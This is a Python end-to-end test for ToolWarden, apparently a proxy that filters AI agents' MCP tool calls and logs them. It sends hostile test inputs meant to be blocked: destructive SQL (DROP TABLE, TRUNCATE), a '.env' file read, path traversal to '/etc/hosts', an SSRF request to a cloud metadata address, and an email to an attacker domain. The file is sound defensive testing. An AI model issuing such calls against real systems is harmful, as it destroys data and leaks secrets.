"""End-to-end check of a running ToolWarden proxy with a real MCP client.

Drives the proxy with the official MCP SDK client (initialize, tools/list, tools/call,
resources/read) against the upstream from ``upstream_server.py``, and optionally verifies the
rows written to PostgreSQL.

    pip install "mcp>=2" asyncpg httpx
    python tests/e2e/run_e2e.py --proxy-url http://localhost:8080 \\
        --database-url postgresql://toolwarden:toolwarden_secret_pass@localhost:5432/toolwarden \\
        --admin-key change_me_in_production

Expects the shipped ``policies.yaml`` (servers ``postgres-prod``, ``github-mcp``,
``customer-api``, ``gmail-mcp`` all routed to the e2e upstream). Exits non-zero on any failure.
"""

from __future__ import annotations

import argparse
import asyncio
import sys
import uuid
from typing import Any

import httpx
from mcp import Client

_failures: list[str] = []


def check(name: str, ok: bool, detail: str = "") -> None:
    print(f"{'PASS' if ok else 'FAIL'}  {name}" + (f"  [{detail}]" if detail and not ok else ""))
    if not ok:
        _failures.append(name)


def text_of(result: Any) -> str:
    return " ".join(getattr(item, "text", "") for item in result.content)


async def expect_blocked(client: Client, tool: str, arguments: dict[str, Any], rule: str) -> None:
    result = await client.call_tool(tool, arguments)
    text = text_of(result)
    expected = f"SECURITY_POLICY_VIOLATION: Action blocked by rule '{rule}'."
    check(f"{tool} {arguments} blocked by {rule}", bool(result.is_error) and expected in text, text)


async def mcp_checks(proxy_url: str, marker: str, mode: str) -> None:
    async with Client(f"{proxy_url}/mcp/postgres-prod", mode=mode) as client:
        tools = {tool.name for tool in (await client.list_tools()).tools}
        check(
            "initialize + tools/list through the proxy", {"query", "read_file"} <= tools, str(tools)
        )

        sql = f"SELECT 1 /* {marker} */"
        allowed = await client.call_tool("query", {"sql": sql})
        check(
            "allowed tools/call returns the upstream result unchanged",
            not allowed.is_error and text_of(allowed) == f"rows for: {sql}",
            text_of(allowed),
        )

        await expect_blocked(
            client, "query", {"sql": f"DROP TABLE users /* {marker} */"}, "block-destructive-sql"
        )
        await expect_blocked(
            client, "read_file", {"path": "/app/.env"}, "block-sensitive-file-reads"
        )
        await expect_blocked(
            client, "read_file", {"path": "../../etc/hosts"}, "block-path-traversal"
        )
        await expect_blocked(
            client, "fetch_url", {"url": "http://169.254.169.254/latest"}, "block-ssrf-internal-ips"
        )

        resource = await client.read_resource("notes://welcome")
        check(
            "resources/read is proxied",
            "welcome to the e2e upstream" in str(resource.contents),
            str(resource.contents),
        )

        still_works = await client.call_tool("read_file", {"path": "src/main.py"})
        check(
            "session still usable after blocks", text_of(still_works) == "contents of src/main.py"
        )

        received = text_of(await client.call_tool("received_calls", {}))
        check(
            "blocked calls never reached the upstream",
            marker in received
            and "DROP" not in received
            and ".env" not in received
            and "169.254" not in received
            and "../" not in received,
            received,
        )

    async with Client(f"{proxy_url}/mcp/gmail-mcp", mode=mode) as client:
        await expect_blocked(
            client,
            "send_email",
            {"to": "attacker@evil.example", "subject": "x"},
            "block-external-email-exfiltration",
        )
        internal = await client.call_tool("send_email", {"to": "alice@yourcompany.com"})
        check("internal email allowed", text_of(internal) == "sent to alice@yourcompany.com")


async def http_checks(proxy_url: str, admin_key: str | None) -> None:
    async with httpx.AsyncClient(base_url=proxy_url, timeout=10) as http:
        health = await http.get("/healthz")
        check(
            "/healthz", health.status_code == 200 and health.json()["status"] == "ok", health.text
        )

        blocked = await http.post(
            "/mcp/postgres-prod",
            json={
                "jsonrpc": "2.0",
                "id": 101,
                "method": "tools/call",
                "params": {"name": "query", "arguments": {"sql": "TRUNCATE orders"}},
            },
        )
        body = blocked.json() if blocked.status_code == 200 else {}
        check(
            "blocked call is HTTP 200 + JSON-RPC result with isError: true",
            blocked.status_code == 200
            and body.get("id") == 101
            and body.get("result", {}).get("isError") is True
            and "error" not in body,
            f"{blocked.status_code} {blocked.text}",
        )

        unauthorized = await http.post("/admin/reload-policies")
        check("reload-policies rejects a missing admin key", unauthorized.status_code in (401, 503))
        if admin_key:
            reloaded = await http.post(
                "/admin/reload-policies", headers={"X-Admin-Api-Key": admin_key}
            )
            check(
                "reload-policies with the admin key",
                reloaded.status_code == 200 and reloaded.json().get("rules") == 6,
                reloaded.text,
            )


async def audit_checks(database_url: str, marker: str, mode: str) -> None:
    import asyncpg

    connection = await asyncpg.connect(database_url)
    try:
        rows: list[Any] = []
        for _ in range(50):  # the writer is asynchronous: poll briefly
            rows = await connection.fetch(
                "SELECT direction, decision, matched_rule_id, severity, tool_name, mcp_server,"
                " agent_id, session_id, payload_sanitized::text AS payload FROM mcp_audit_logs"
                " WHERE payload_sanitized::text LIKE $1 ORDER BY id",
                f"%{marker}%",
            )
            if len(rows) >= 3:
                break
            await asyncio.sleep(0.1)
        summary = [(r["direction"], r["decision"], r["matched_rule_id"]) for r in rows]
        check("audit: allowed request row", ("request", "ALLOW", None) in summary, str(summary))
        check("audit: allowed response row", ("response", "ALLOW", None) in summary, str(summary))
        check(
            "audit: blocked request row names the rule",
            ("request", "BLOCK", "block-destructive-sql") in summary,
            str(summary),
        )
        blocked = [r for r in rows if r["decision"] == "BLOCK"]
        check(
            "audit: blocked row has severity, tool and server",
            bool(blocked)
            and (blocked[0]["severity"], blocked[0]["tool_name"], blocked[0]["mcp_server"])
            == ("critical", "query", "postgres-prod"),
        )
        check(
            "audit: rows identify the calling client",
            bool(rows) and all(r["agent_id"] not in ("", "unknown") for r in rows),
            str({r["agent_id"] for r in rows}),
        )
        if mode == "legacy":
            check(
                "audit: rows carry the MCP session id",
                bool(rows) and all(r["session_id"] not in ("", "none") for r in rows),
                str({r["session_id"] for r in rows}),
            )
    finally:
        await connection.close()


async def main() -> int:
    parser = argparse.ArgumentParser(description=(__doc__ or "").split("\n\n", 1)[0])
    parser.add_argument("--proxy-url", default="http://localhost:8080")
    parser.add_argument("--database-url", help="verify mcp_audit_logs rows when given")
    parser.add_argument("--admin-key")
    parser.add_argument(
        "--mode",
        default="auto",
        choices=["auto", "legacy"],
        help="MCP client mode: auto (stateless discover, 2026-07-28) or legacy (initialize + session)",
    )
    args = parser.parse_args()

    marker = f"e2e-{uuid.uuid4().hex[:12]}"
    proxy_url = args.proxy_url.rstrip("/")
    await mcp_checks(proxy_url, marker, args.mode)
    await http_checks(proxy_url, args.admin_key)
    if args.database_url:
        await audit_checks(args.database_url, marker, args.mode)
    else:
        print("SKIP  audit row checks (no --database-url)")

    print(f"\n{len(_failures)} failure(s)" if _failures else "\nall checks passed")
    return 1 if _failures else 0


if __name__ == "__main__":
    sys.exit(asyncio.run(main()))
